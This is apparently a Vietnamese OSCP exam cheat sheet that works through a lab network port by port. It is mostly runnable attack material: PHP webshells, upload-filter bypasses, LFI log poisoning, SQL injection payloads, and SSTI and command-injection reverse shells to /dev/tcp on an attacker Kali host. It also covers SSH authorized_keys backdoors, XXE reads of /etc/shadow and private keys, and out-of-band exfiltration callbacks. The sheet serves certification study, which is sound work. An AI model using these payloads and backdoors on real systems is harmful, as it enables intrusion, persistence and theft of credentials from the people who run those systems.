# OSCP PEN-200 — Cheat Sheet Thi Thực Chiến (FULL)

> **Cấu trúc thi:** 5h · 6 máy · 4 Linux · 2 Windows · 1 Domain (AD)
> **3 vùng mạng:** Kali → DMZ → Nội bộ → AD · Tối đa 2 lớp proxy · CVE focus: 2023+

---

## 🗺️ EXAM TOPOLOGY & CHIẾN LƯỢC

### Sơ đồ lab cụ thể (thầy cung cấp)

```
Kali (tun0)
   │  Vùng 1 — Tiếp cận trực tiếp từ Kali
   ├──► WEB01 (Linux)   ─┐
   ├──► MAIL01 (Linux)   ├─► 2 con có chain với nhau (khai thác con 1 trước → con 2)
   ├──► VPN01 (Linux)   ─┘
   ├──► CODE01 (Linux)  ─── độc lập (không cần info từ con khác)
   │
   │  [1 trong 4 con trên có 2 card mạng → là pivot sang Vùng 2]
   │  Vùng 2 — Chỉ tiếp cận qua pivot
   └──► JUMP01 (Windows)  ◄── pivot, dual-homed
           │
           │  [JUMP01 kết nối sang Vùng 3]
           │  Vùng 3 — Chỉ tiếp cận qua JUMP01
           └──► DC01 (Windows)  ◄── Domain Controller, cô lập hoàn toàn
```

**Lưu ý quan trọng về lab:**
- **Không có UDP!** Không cần check SNMP, IPMI trong lab này
- **JUMP01 là Windows** — pivot box, cần pivot qua đây để vào DC01
- **Vùng 1 có 2 máy độc lập** (không cần info từ nhau) + 2 máy có chain (phải crack con 1 trước)
- Phải **recon** mới biết con nào có 2 card mạng (đừng đoán)
- **DC01**: đường vào dễ (từ user thường), **leo quyền SYSTEM mới khó**
- Mã khai thác (exploit code): **tìm online** — thầy đã cài sẵn công cụ cần thiết

**Thứ tự chiến lược:**
1. Recon song song tất cả máy Vùng 1 (nmap đồng thời)
2. Khai thác → PrivEsc → Dump creds **HOÀN TOÀN** mới sang máy tiếp theo
3. Phát hiện dual-homed machine → đặt pivot NGAY
4. Vào JUMP01 (Windows) → pivot sang DC01
5. DC01: vào dễ, leo quyền mới khó (focus thời gian ở đây)

**Time budget (5h = 300 phút):**
- Recon đầu (nmap song song): 15 phút
- Mỗi máy Vùng 1: 30–40 phút · PrivEsc + pivot: 20 phút/máy · AD final: 40 phút

---

## 🔍 HOST DISCOVERY

> Mục tiêu: tìm xem IP nào đang "sống" trong subnet trước khi scan sâu hơn.

```bash
# Ping sweep sạch — gửi ICMP ping đến tất cả 254 host song song.
# Mỗi ping chờ tối đa 1 giây → quét xong subnet trong ~2 giây.
# "set +m" tắt thông báo background job nên output chỉ hiện IP alive.
# Dùng cái này khi quét mạng nội bộ qua pivot.
(set +m
for i in $(seq 1 254); do
  (ping -c1 -W1 172.16.50.$i &>/dev/null && echo "UP: 172.16.50.$i") &
done; wait) 2>/dev/null

# Thay subnet: đổi SUBNET=... rồi chạy
SUBNET=192.168.100
for i in $(seq 1 254); do
  (ping -c1 -W1 ${SUBNET}.$i &>/dev/null && echo "UP: ${SUBNET}.$i") &
done; wait

# Windows PowerShell — tương đương ping sweep, chỉ in host nào trả lời
1..254 | ForEach-Object {
  $ip = "192.168.1.$_"
  if (Test-Connection -Count 1 -Quiet $ip -ErrorAction SilentlyContinue) { Write-Host "UP: $ip" }
}

# fping: tool chuyên ping nhiều host, nhanh hơn vòng lặp trên
# Chỉ in host còn sống, bỏ host chết
fping -a -g 192.168.100.0/24 2>/dev/null

# nmap discovery: scan nhanh xem host nào online, lấy danh sách IP
nmap -sn 192.168.100.0/24 -oG - | grep "Up" | awk '{print $2}'

# arp-scan: dùng ARP thay ICMP — hiệu quả hơn trong cùng mạng LAN vì ARP không bị firewall chặn
arp-scan --interface=eth0 192.168.100.0/24

# Scan qua proxychains khi đã có tunnel vào vùng sâu hơn
# Phải dùng TCP connect scan vì ICMP không đi qua proxy được
proxychains nmap -sT -Pn --open -p 22,80,443,445,3389 192.168.1.0/24
```

**Nmap chiến lược — 2 bước:**

**Giải thích flags Nmap quan trọng:**

| Flag | Ý nghĩa |
|---|---|
| `-p-` | Scan TẤT CẢ 65535 port (mặc định chỉ 1000 port phổ biến) |
| `--min-rate 5000` | Gửi tối thiểu 5000 packet/giây — nhanh nhưng có thể miss trên mạng chậm |
| `-Pn` | Tắt ping check — không test host alive trước (nhiều máy block ICMP nhưng vẫn có service) |
| `-sV` | Detect **version** của service — biết version → tra CVE chính xác |
| `-sC` | Chạy default **scripts** — tự động check thêm: anonymous FTP, SMB info, SSL cert... |
| `-sT` | TCP connect scan — dùng khi scan qua proxychains (SYN scan `-sS` cần raw socket) |
| `-sS` | SYN scan (default, cần root) — nhanh hơn, ít bị log hơn `-sT` |
| `-sU` | UDP scan — DNS(53), SNMP(161), NFS(2049) chạy UDP |
| `-oN file` | Lưu output dạng Normal (đọc được) |
| `-oG file` | Lưu dạng Grepable — dễ dùng với `grep`, `awk` để extract ports |
| `--open` | Chỉ hiện port đang mở (bỏ filtered/closed) |
| `--script` | Chạy script cụ thể, ví dụ `--script smb-vuln-ms17-010` |

```bash
# ═══ BƯỚC 1: Scan nhanh TẤT CẢ port ═══
# Chạy: [KALI]
nmap -p- --min-rate 5000 -Pn IP -oN ports.txt
# Nhiều máy giấu SSH ở 2222, web ở 8443, Tomcat ở 8080 → scan hết

# ═══ BƯỚC 2: Scan chi tiết port tìm được ═══
# Chạy: [KALI] — extract ports từ bước 1 rồi scan -sV -sC
ports=$(grep "^[0-9]" ports.txt | cut -d'/' -f1 | tr '\n' ',')
nmap -sV -sC -p $ports IP -oN detail.txt

# ═══ BƯỚC 3: Đọc kết quả → plan attack ═══
# Port 21  FTP  → thử anonymous login, tìm file có creds
# Port 22  SSH  → thử creds tìm được, brute nếu không có
# Port 25  SMTP → enum users qua VRFY/EXPN
# Port 80  HTTP → gobuster + nikto + xem source
# Port 139/445 SMB → smbclient -L → smbmap → enum4linux
# Port 389 LDAP → ldapsearch anonymous → tìm pass trong description
# Port 3306 MySQL → thử root:blank, root:root
# Port 1433 MSSQL → thử sa:blank → xp_cmdshell
# Port 3389 RDP → xfreerdp với creds tìm được
# Port lạ → nmap -sV --version-intensity 9 → nc/curl thử banner

# UDP (nếu còn thời gian):
nmap -sU --top-ports 20 IP
```

---

## 🔌 PORT → DỊCH VỤ → WORKFLOW CHI TIẾT

---

### Port 21 — FTP
> FTP dùng để truyền file. Lỗi phổ biến nhất là cho phép **anonymous login** (vào không cần tài khoản) hoặc cho phép **ghi file** lên thư mục web — từ đó upload shell.

```bash
# ═══ BƯỚC 1: Đăng nhập anonymous ═══
# Chạy: [KALI]
ftp IP
# Connected to 192.168.1.10.
# 220 (vsFTPd 3.0.3)
# Name: anonymous          ← gõ anonymous
# 331 Please specify the password.
# Password:                ← Enter (để trống)
# 230 Login successful.    ← THÀNH CÔNG!

# ═══ BƯỚC 2: Liệt kê file (kể cả file ẩn) ═══
ftp> ls -la
# drwxr-xr-x    2 0        0            4096 Jan 10 10:00 .
# drwxr-xr-x    2 0        0            4096 Jan 10 10:00 ..
# -rw-r--r--    1 0        0             512 Jan 10 09:55 note.txt       ← đọc ngay
# -rw-r--r--    1 0        0            2048 Jan 10 09:50 backup.zip     ← tải về
# drwxr-xr-x    2 0        0            4096 Jan 10 09:00 uploads        ← vào xem

# ═══ BƯỚC 3: Tải file & xem nội dung ═══
ftp> binary        # BẮT BUỘC trước khi tải exe/php — nếu không file bị corrupt
ftp> get note.txt  # tải file về Kali (cùng thư mục đang đứng)
ftp> get backup.zip
ftp> cd uploads
ftp> ls

# ═══ BƯỚC 4: Đọc file tải về ═══
# Chạy: [KALI]
cat note.txt
# → "Credentials: admin:SuperSecret2024!"  → thử SSH, web login ngay!
unzip backup.zip && ls -la    # giải nén backup → tìm source code, config

# ═══ BƯỚC 5: Nếu FTP có quyền WRITE → upload webshell ═══
ftp> put shell.php    # upload PHP shell vào webroot → truy cập http://IP/shell.php
# Kiểm tra quyền write: ls -la → drwxrwxrwx = có thể write

# Tải nhanh toàn bộ FTP server:
wget -m ftp://anonymous:anonymous@IP

# ═══ Nếu anonymous bị chặn ═══
hydra -L users.txt -P rockyou.txt IP ftp -t 4
# [21][ftp] host: 192.168.1.10   login: ftpuser   password: ftppass123

# vsftpd 2.3.4 backdoor: username kết thúc bằng ':)' → root shell port 6200
searchsploit vsftpd 2.3.4
```

---

### Port 22 — SSH
> SSH cho phép đăng nhập remote shell được mã hoá. Mục tiêu: tìm **private key** (`id_rsa`) hoặc **reuse password** từ dịch vụ khác.

```bash
# Đăng nhập cơ bản với password
ssh user@IP

# Đăng nhập bằng private key — hay tìm được trong /home/user/.ssh/, backup, config file
# Phải đổi permission thành 600, nếu không SSH từ chối dùng key
chmod 600 id_rsa
ssh -i id_rsa user@IP

# Xem version SSH để tra CVE
# OpenSSH trước 7.7 bị lỗi username enumeration (biết user nào tồn tại)
nmap -sV -p 22 IP

# Brute force SSH với danh sách user và password
hydra -L users.txt -P rockyou.txt IP ssh -t 4

# Local port forwarding: truy cập service nội bộ của target từ Kali
# Ví dụ: target có web chỉ listen trên 127.0.0.1:8080 → không thấy từ ngoài
# Lệnh này tạo tunnel: Kali:8080 → target:8080
ssh -L 8080:127.0.0.1:8080 user@IP

# Dynamic SOCKS5 proxy qua SSH — dùng như Chisel nhưng cần SSH creds
# Sau lệnh này: proxychains route traffic qua target
ssh -D 1080 user@IP

# ─── Thêm SSH public key vào target → backdoor SSH ổn định ───
# Dùng khi: đã có RCE hoặc shell không ổn định, muốn SSH vào thoải mái sau đó

# Bước 1: Trên KALI — tạo key pair (nếu chưa có)
ssh-keygen -t rsa -b 4096 -f ~/.ssh/id_rsa   # tạo private key + public key
# Hoặc dùng key sẵn có. Lấy nội dung public key:
cat ~/.ssh/id_rsa.pub
# → ssh-rsa AAAAB3NzaC1yc2E... (chuỗi dài này)

# Bước 2: Trên TARGET (qua RCE/shell hiện tại) — thêm public key vào authorized_keys
# Thư mục .ssh phải tồn tại và đúng permission, nếu không SSH từ chối
mkdir -p ~/.ssh                                    # tạo thư mục .ssh nếu chưa có
chmod 700 ~/.ssh                                   # chỉ owner mới được đọc
echo "PASTE_PUBLIC_KEY_ĐÃ_COPY_Ở_BƯỚC_1" >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys                   # chỉ owner mới được đọc — SSH bắt buộc!

# Bước 3: Từ KALI — SSH vào không cần password
ssh -i ~/.ssh/id_rsa user@IP

# ─── Root SSH backdoor (nếu đã leo được root) ───
# Thêm key vào /root/.ssh/ → SSH trực tiếp vào root
mkdir -p /root/.ssh && chmod 700 /root/.ssh
echo "PASTE_PUBLIC_KEY" >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys
# Kali: ssh -i ~/.ssh/id_rsa root@IP

# ─── One-liner: tự động lấy key từ Kali và inject (khi target có curl) ───
# Kali serve public key: python3 -m http.server 80
# Target chạy:
curl http://KALI_IP/id_rsa.pub >> ~/.ssh/authorized_keys
```

---

### Port 25 / 587 — SMTP
> SMTP dùng để gửi email. Hay bị misconfigured cho **enumerate username** (biết tài khoản nào tồn tại) hoặc **open relay** (gửi email đến bất kỳ đâu không cần xác thực).

```bash
# Kết nối thủ công để kiểm tra khả năng enumerate user
nc IP 25
EHLO test                # giới thiệu với server — server trả danh sách tính năng hỗ trợ
VRFY root                # hỏi server: user "root" có tồn tại không?
                         # → 252 = tồn tại, 550 = không tồn tại
EXPN admins              # hỏi server: nhóm "admins" gồm những ai? (leak email nội bộ)

# Tự động enumerate nhiều username từ file
smtp-user-enum -M VRFY -U /usr/share/seclists/Usernames/top-usernames-shortlist.txt -t IP

# Test open relay: thử gửi email từ người lạ đến người lạ qua server này
# Nếu thành công → server bị abuse spam, cũng có thể phishing nội bộ
swaks --to victim@domain --from attacker@domain --server IP
```

---

### Port 53 — DNS
> DNS chuyển tên miền thành IP. **Zone transfer** là lệnh cho phép sao chép toàn bộ bản ghi DNS — nếu server misconfigured, nhận về danh sách tất cả hostname nội bộ.

```bash
# ═══ BƯỚC 1: Zone transfer ═══
# Chạy: [KALI]
dig axfr @IP domain.local
# ; <<>> DiG 9.16 <<>> axfr @192.168.1.10 corp.local
# corp.local.    SOA    dc01.corp.local. ...
# corp.local.    A      192.168.1.10
# dc01.corp.local.  A   192.168.1.10     ← Domain Controller!
# web.corp.local.   A   192.168.1.20     ← web server!
# dev.corp.local.   A   192.168.1.30     ← dev server!
# db.corp.local.    A   192.168.1.40     ← database server!
# AXFR Thành công! → biết toàn bộ topology mạng nội bộ

# TIẾP THEO: thêm tất cả hostname vào /etc/hosts
echo "192.168.1.10 dc01.corp.local corp.local" >> /etc/hosts
echo "192.168.1.20 web.corp.local" >> /etc/hosts
echo "192.168.1.30 dev.corp.local" >> /etc/hosts
# Rồi: nmap scan từng IP mới tìm được, truy cập http://web.corp.local

# ═══ Nếu zone transfer thất bại ═══
host -l domain.local IP           # cách khác thử zone transfer
dnsrecon -d domain.local -t axfr -n IP

# Brute force subdomain
gobuster dns -d domain.local \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -r IP
# Found: dev.corp.local   ← tìm thấy subdomain ẩn!
```

---

### Port 80 / 443 — HTTP/HTTPS
> Web là vector tấn công phổ biến nhất. Quy trình: **fingerprint** → **dò thư mục** → **tìm lỗ hổng** (SQLi, LFI, Upload, CMDi).

```bash
# ═══ BƯỚC 1: Fingerprint — biết mình đang đối mặt với gì ═══
# Chạy: [KALI]
whatweb http://IP
# http://192.168.1.10 [200 OK] Apache[2.4.49], PHP[7.4.21], WordPress[5.8.1]
# → WordPress 5.8.1 → tra exploit: wpscan --url http://IP --enumerate vp,u

curl -sI http://IP
# Server: Apache/2.4.49          → CVE-2021-41773 path traversal!
# X-Powered-By: PHP/7.4.21       → phiên bản PHP
# Set-Cookie: PHPSESSID=...       → PHP session

curl http://IP/robots.txt
# User-agent: *
# Disallow: /admin/               ← VÀO NGAY!
# Disallow: /backup/              ← TẢI VỀ!
# Disallow: /api/v2/

# ═══ BƯỚC 2: Dò thư mục — tìm hidden paths ═══
# Chạy: [KALI]
gobuster dir -u http://IP \
  -w /usr/share/seclists/Discovery/Web-Content/raft-small-directories.txt \
  -x php,html,txt,bak,old,zip -t 40
# /admin                (Status: 301) [Size: 316]  → /admin/ redirect
# /login.php            (Status: 200) [Size: 1234] ← thử creds!
# /config.php.bak       (Status: 200) [Size: 512]  ← TẢI VỀ NGAY!
# /uploads              (Status: 200) [Size: 892]  ← xem files, thử upload
# /backup.zip           (Status: 200) [Size: 45678]← giải nén tìm creds

# TIẾP THEO khi thấy /admin → mở browser + thử default creds:
# admin:admin | admin:password | admin:123456 | admin:[tên app]

# TIẾP THEO khi thấy .bak/.zip:
curl http://IP/config.php.bak -o config.php.bak && cat config.php.bak
# define('DB_PASSWORD', 'db_pass_2024!');   ← DATABASE CREDS!

# ffuf: tương tự gobuster nhưng tự lọc 404 false positive
ffuf -u http://IP/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -ac -e .php,.bak,.zip,.old -t 40

# ═══ BƯỚC 3: Check backup file nhanh ═══
# Chạy: [KALI]
for f in index config login admin db wp-config; do
  for ext in .bak .old ~ .php.bak; do
    code=$(curl -s -o /dev/null -w "%{http_code}" http://IP/${f}${ext})
    [ "$code" != "404" ] && echo "FOUND [$code]: http://IP/${f}${ext}"
  done
done
# FOUND [200]: http://IP/config.bak   ← tìm thấy!

# HTTPS: bỏ qua lỗi certificate (lab dùng cert tự ký)
curl -sk https://IP/

# Đọc certificate → tìm hostname nội bộ trong CN/SAN → thêm vào /etc/hosts
openssl s_client -connect IP:443 2>/dev/null | openssl x509 -noout -text | grep -A5 "Subject:"
# Subject: CN = internal.corp.local   ← thêm vào /etc/hosts!
```

**VHOST / Subdomain Enumeration:**
> Một IP có thể chạy nhiều website khác nhau, phân biệt qua `Host` header. Nếu không biết tên, không thấy được website đó.

```bash
# Chạy: [KALI]
# Bước 1: đo kích thước response "mặc định" (sai host)
curl -s http://IP/ | wc -c
# → 1024 bytes = kích thước page mặc định

# Bước 2: fuzz VHOST, lọc bỏ response có size 1024 (sai)
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -u http://IP -H "Host: FUZZ.target.htb" -fs 1024 -t 40
# dev                     [Status: 200, Size: 4521, Words: 234]  ← TÌM THẤY!
# admin                   [Status: 302, Size: 0]                 ← redirect!
# api                     [Status: 200, Size: 2341]              ← API endpoint

# Bước 3: thêm vào /etc/hosts để truy cập
echo "IP dev.target.htb admin.target.htb api.target.htb" >> /etc/hosts

# Bước 4: enum tiếp từng VHOST mới tìm được (gobuster dir lại)
gobuster dir -u http://dev.target.htb \
  -w /usr/share/seclists/Discovery/Web-Content/raft-small-directories.txt \
  -x php,html,txt -t 40
```

**Git / Backup File Exposure:**
> Nhiều web server bị để lộ `.git/` directory → dump toàn bộ source code → tìm hardcoded credentials.

```bash
# ═══ BƯỚC 1: Kiểm tra .git có lộ không ═══
# Chạy: [KALI]
curl -s http://IP/.git/HEAD
# ref: refs/heads/main     ← CÓ! → dump được
# 404 Not Found            ← không có, chuyển sang kiểm tra backup

# ═══ BƯỚC 2: Dump toàn bộ source code ═══
# Chạy: [KALI]
git-dumper http://IP/.git/ /tmp/git_dump/
# [*] Testing http://IP/.git/HEAD [200]
# [*] Fetching .git/index
# [*] Fetching .git/objects/...
# [*] Running git checkout .
# Output: thư mục /tmp/git_dump/ chứa toàn bộ source code

# ═══ BƯỚC 3: Xem lịch sử commit ═══ ← QUAN TRỌNG!
cd /tmp/git_dump/
git log --oneline
# a3f9b2c Remove hardcoded credentials     ← commit này ĐÁNG NGHI!
# b1c4d8e Add database connection
# f7a2e91 Initial commit

git log --all --oneline             # xem cả branch khác / stash
git log --oneline --graph --all     # visualize branches

# ═══ BƯỚC 4: Xem chi tiết commit đáng nghi ═══
git show a3f9b2c    # xem commit đã xóa → thường chứa credentials cũ!
# -DB_PASSWORD=SuperSecret2024!   ← TÌM THẤY TRONG DIFF! (dòng "-" = bị xóa)
# -API_KEY=sk-proj-abc123...
# +DB_PASSWORD=***REMOVED***       ← thay bằng placeholder

git diff HEAD~1 HEAD                # so sánh commit cuối vs trước đó
git diff a3f9b2c b1c4d8e            # so sánh 2 commit cụ thể

# ═══ BƯỚC 5: Search tự động trong toàn bộ history ═══
git log -p --all | grep "^-" | grep -i "pass\|key\|secret\|token\|api"
# ^ Chỉ lấy dòng bị XÓA (dòng bắt đầu "-") có từ khóa nhạy cảm

git log -p --all | grep -A5 -B5 -i "password\|secret\|key\|token"
# -A5 -B5 = 5 dòng context trước và sau mỗi match

# ═══ BƯỚC 6: Tìm file bị xóa trong git history ═══
git log --all --full-history --diff-filter=D --summary | grep "delete"
# → delete mode 100644 config/database.php   ← file bị xóa!
git show a3f9b2c:config/database.php        # xem nội dung file tại commit đó

git log --all --full-history -- "*.env" "*.conf" "config.*"
git show HEAD~3:config/database.php   # xem file ở commit cũ

# ═══ BƯỚC 7: Checkout commit cũ để xem full source ═══
git stash                           # save working tree trước
git checkout a3f9b2c                # vào commit cũ
ls -la && cat config/database.php   # xem tất cả files tại thời điểm đó
git checkout main                   # quay về main

# ═══ BƯỚC 8: Grep source code hiện tại ═══
# Chạy: [KALI]
grep -r "password\|passwd\|secret\|api_key\|token\|credential" /tmp/git_dump/ \
  --include="*.php" --include="*.py" --include="*.conf" -l
# → config/database.php   ← mở file này

grep -ri "password\s*=" /tmp/git_dump/ | grep -v ".git"
# config/db.php:  $password = "dbpass123!";

# ═══ File backup và config hay bị quên ═══
# Chạy: [KALI]
curl http://IP/.env                  # → DB_PASS=abc123, AWS_KEY=AKIA...
curl http://IP/config.php.bak        # → backup file PHP
curl http://IP/wp-config.php.bak     # WordPress config backup
curl http://IP/.htpasswd             # → admin:$apr1$... → john crack
curl http://IP/phpinfo.php           # → leak /var/www/html, extension list

# Gobuster tìm backup (thêm extension .bak .old):
gobuster dir -u http://IP -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -x php,php.bak,bak,old,zip,tar.gz,conf,config,sql -t 40
# /config.php.bak (Status: 200) [Size: 1234]  ← TẢI VỀ NGAY!
```

**JWT Attacks:**
> JWT token dùng để xác thực session. Nhiều lỗi cấu hình cho phép forge token với quyền admin.

```bash
# Decode JWT (không cần key) — xem payload
# JWT format: header.payload.signature (base64url encoded)
echo "PAYLOAD_PART" | base64 -d 2>/dev/null | python3 -m json.tool

# jwt_tool — Swiss knife cho JWT attacks
jwt_tool TOKEN -t http://IP/api/admin     # auto scan common vulnerabilities

# Attack 1: Algorithm None (bỏ signature hoàn toàn)
# Server không verify → accept token không có chữ ký
jwt_tool TOKEN -X a                       # -X a = alg:none attack

# Attack 2: RS256 → HS256 (dùng public key làm HMAC secret)
# Nếu server dùng RS256 nhưng accept HS256:
jwt_tool TOKEN -S hs256 -k public_key.pem # sign bằng public key như HMAC

# Attack 3: Brute force secret (nếu dùng HS256 với secret yếu)
hashcat -a 0 -m 16500 token.txt rockyou.txt    # -m 16500 = JWT HS256

# Manual: sửa payload → đổi "role":"user" thành "role":"admin" → forge signature
# Thay USER bằng admin trong payload, re-encode
python3 -c "
import base64, json
payload = {'user': 'admin', 'role': 'admin'}
p = base64.urlsafe_b64encode(json.dumps(payload).encode()).rstrip(b'=')
print(p.decode())
"
```

**SQL Injection:**
> SQLi xảy ra khi input của user được nhúng thẳng vào câu lệnh SQL. Có thể đọc/ghi database, và đôi khi leo lên shell.

```bash
# sqlmap tự động tìm và khai thác SQLi — test parameter ?id=
sqlmap -u "http://IP/page?id=1" --dbs --batch
# Sau khi biết database, dump table users để lấy hash
sqlmap -u "http://IP/page?id=1" -D dbname -T users --dump --batch
# SQLi trên form đăng nhập (POST request)
sqlmap -u "http://IP/login.php" --data "user=admin&pass=x" --dbs --batch --level 2
# Nếu MySQL có quyền FILE → có thể lấy shell thẳng
sqlmap -u "http://IP/page?id=1" --os-shell --batch

# Manual payload khi sqlmap bị WAF block:
' OR 1=1-- -        # Luôn đúng → bypass login (1=1 không bao giờ sai)
admin'-- -          # Đăng nhập thẳng vào tài khoản admin, bỏ qua check password
' UNION SELECT null,null,@@version-- -   # Lấy version database để tra CVE
' AND SLEEP(3)-- -  # Nếu web chậm hẳn 3 giây → xác nhận có SQLi (blind)
```

**LFI → RCE:**
> LFI (Local File Inclusion) — web đọc file dựa vào input user → đọc được `/etc/passwd`, private key... Kết hợp với log poisoning → chạy được code tùy ý.

```bash
# Test: thay giá trị parameter bằng đường dẫn file → xem có trả về nội dung file không
?page=../../../../etc/passwd
?file=../../../../etc/passwd
# ../../../../ là "đi lên 4 thư mục" từ webroot về / rồi xuống /etc/passwd

# Bypass filter (server tự xóa "../"):
?file=....//....//....//etc/passwd     # dùng ....// thay ../ để tránh bị lọc
?file=php://filter/convert.base64-encode/resource=/etc/passwd  # nhận file dạng base64

# Log Poisoning → RCE:
# Bước 1: ghi PHP code vào access.log bằng cách đặt code trong User-Agent header
curl -A '<?php system($_GET["cmd"]); ?>' http://IP/
# Bước 2: include file log qua LFI → PHP trong log được thực thi → RCE!
?file=../../../../var/log/apache2/access.log&cmd=id
# Thử thêm: /var/log/httpd/access_log (CentOS), /proc/self/fd/2

?file=data://text/plain,<?php+system($_GET['cmd']);?>   # inject PHP trực tiếp vào URL
```

**File Upload Bypass:**
> Server cho upload file nhưng chặn `.php` → thử các extension thay thế mà server vẫn execute như PHP.

```bash
# ══ 1. Blacklist extension bypass ══
# Server chặn .php nhưng quên .php5, .phtml... → thử lần lượt
shell.php5 → shell.php7 → shell.phtml → shell.phar → shell.php%00.jpg

# ══ 2. Case / encoding bypass ══
shell.pHp → shell.PHP → shell.Php          # server check case-sensitive
shell.php%20 → shell.php%0a               # trailing space / newline
shell.php. → shell.php::$DATA             # Windows NTFS alternate data stream

# ══ 3. Double extension bypass ══
# Server chỉ check extension cuối → đặt .php trước .jpg
shell.php.jpg → shell.jpg.php → shell.php%00.jpg (null byte)

# ══ 4. Content-Type bypass (đổi MIME type trong Burp) ══
# Gửi .php bình thường nhưng sửa Content-Type: image/jpeg trong Burp
Content-Type: image/jpeg   # server chỉ check header, không check nội dung

# ══ 5. Magic bytes bypass (giả lập JPEG/PNG header) ══
# Server đọc 4 byte đầu xác định file type → nhét magic bytes vào đầu
printf '\xff\xd8\xff\xe0' > s.php.jpg          # JPEG header
echo '<?php system($_GET["cmd"]); ?>' >> s.php.jpg
printf '\x89PNG\r\n\x1a\n' > s.php.png         # PNG header
echo '<?php system($_GET["cmd"]); ?>' >> s.php.png

# ══ 6. SVG/XML bypass (nếu server nhận ảnh vector) ══
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert(1)</script>
</svg>

# ══ 7. Zip/archive upload bypass ══
# App unzip tự động → tạo file PHP bên trong
mkdir shell_dir && echo '<?php system($_GET["cmd"]); ?>' > shell_dir/cmd.php
zip -r shell.zip shell_dir/
# Upload shell.zip → app extract → truy cập /uploads/shell_dir/cmd.php

# ══ 8. .htaccess bypass (Apache) ══
# Upload .htaccess trước để map extension .xxx thành PHP
echo 'AddType application/x-httpd-php .txt' > .htaccess
# Sau đó upload shell.txt → server execute như PHP

# webshell tối giản
echo '<?php system($_GET["cmd"]); ?>' > shell.php
# Sau khi upload: truy cập http://IP/uploads/shell.php?cmd=whoami
```

**Command Injection:**
> App lấy input user truyền thẳng vào lệnh shell → chèn thêm lệnh khác vào sau.

```bash
# Test bằng cách thêm lệnh vào sau giá trị bình thường (ví dụ IP ping target)
127.0.0.1; id      # ; chạy lệnh tiếp theo bất kể lệnh trước OK hay fail
127.0.0.1 | id     # | dùng output lệnh trước làm input lệnh sau
127.0.0.1 && id    # && chỉ chạy lệnh sau nếu lệnh trước thành công
127.0.0.1 $(id)    # $() thực thi trong subshell, kết quả nhúng vào lệnh chính

# Bypass filter chặn dấu cách: ${IFS} = khoảng trắng trong bash
127.0.0.1;bash${IFS}-c${IFS}'bash${IFS}-i${IFS}>&${IFS}/dev/tcp/KALI/4444${IFS}0>&1'

# Xác nhận RCE bằng ping trước khi thả reverse shell — an toàn hơn
# Mở tcpdump trên Kali: nếu thấy gói ICMP về = command injection hoạt động
tcpdump -i tun0 icmp
# Payload gửi lên: 127.0.0.1; ping -c1 KALI_IP
```

**SSTI — Server-Side Template Injection:**
> Framework dùng template engine (Jinja2, Twig, FreeMarker...) render HTML. Nếu input user được nhúng thẳng vào template → chạy code trên server.

```bash
# Test: gửi các payload đơn giản → xem server trả về kết quả tính toán không
{{7*7}}          → 49 = Jinja2/Twig dính
${7*7}           → 49 = FreeMarker/EL
<%= 7*7 %>       → 49 = ERB (Ruby)
#{7*7}           → 49 = Ruby Slim

# Jinja2 (Python/Flask) RCE — đọc file hệ thống
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}

# Jinja2 RCE ngắn gọn hơn
{{lipsum.__globals__.os.popen('id').read()}}

# Jinja2 → reverse shell
{{config.__class__.__init__.__globals__['os'].popen('bash -c "bash -i >& /dev/tcp/KALI/4444 0>&1"').read()}}

# Twig (PHP) RCE
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}

# FreeMarker (Java) RCE
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}

# Tool tự động detect và khai thác SSTI
# pip install tplmap
python3 tplmap.py -u "http://IP/page?name=test" --os-shell
```

**XXE — XML External Entity:**
> App parse XML từ user nhưng không disable external entity → đọc file hệ thống từ trong XML.

```bash
# Test cơ bản: inject entity vào XML request (Burp Suite bắt request có XML)
# Payload thêm vào đầu XML:
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>

# Đọc file nhạy cảm
<!ENTITY xxe SYSTEM "file:///etc/shadow">
<!ENTITY xxe SYSTEM "file:///home/user/.ssh/id_rsa">
<!ENTITY xxe SYSTEM "file:///var/www/html/config.php">
<!ENTITY xxe SYSTEM "file:///proc/self/environ">    # environment variables

# SSRF via XXE: gọi internal service
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
<!ENTITY xxe SYSTEM "http://127.0.0.1:8080/internal-api">

# Bypass filter bằng PHP wrapper
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
# → decode base64 output để đọc file

# Nếu không thấy output (blind XXE): dùng OOB exfiltration
# [KALI] nc -lvnp 80 (hoặc python3 http.server)
<!ENTITY % xxe SYSTEM "http://KALI_IP/?data=">
# → xem log trên Kali: có request = XXE hoạt động
```

**SSRF — Server-Side Request Forgery:**
> App fetch URL do user cung cấp → dùng server làm proxy để scan mạng nội bộ, đọc metadata, bypass firewall.

```bash
# Test: thay URL bằng Kali → xem có request về không
# Payload thử:
?url=http://KALI_IP/test
?fetch=http://KALI_IP/test
?redirect=http://KALI_IP/test

# Scan port nội bộ (thời gian response khác nhau = port open/closed)
?url=http://127.0.0.1:22        # SSH
?url=http://127.0.0.1:3306      # MySQL
?url=http://127.0.0.1:8080      # web nội bộ

# Cloud metadata (AWS IMDSv1)
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Bypass filter chặn IP
?url=http://0177.0.0.1/         # octal bypass cho 127.0.0.1
?url=http://2130706433/         # decimal bypass cho 127.0.0.1
?url=http://127.1/              # short form
?url=http://[::1]/              # IPv6 loopback

# Đọc file nội bộ qua SSRF
?url=file:///etc/passwd
?url=file:///C:/Windows/win.ini
```

---

### Port 110 / 995 — POP3
> POP3 để đọc email. Email nội bộ thường chứa **password reset**, **credentials được gửi qua mail**, thông tin nhạy cảm.

```bash
# Kết nối thủ công để đọc email
telnet IP 110
USER admin          # gửi username
PASS password       # gửi password
LIST                # xem có bao nhiêu email, size mỗi cái
RETR 1              # đọc email số 1 → TÌM CREDS, INTERNAL IP, THÔNG TIN NHẠY CẢM
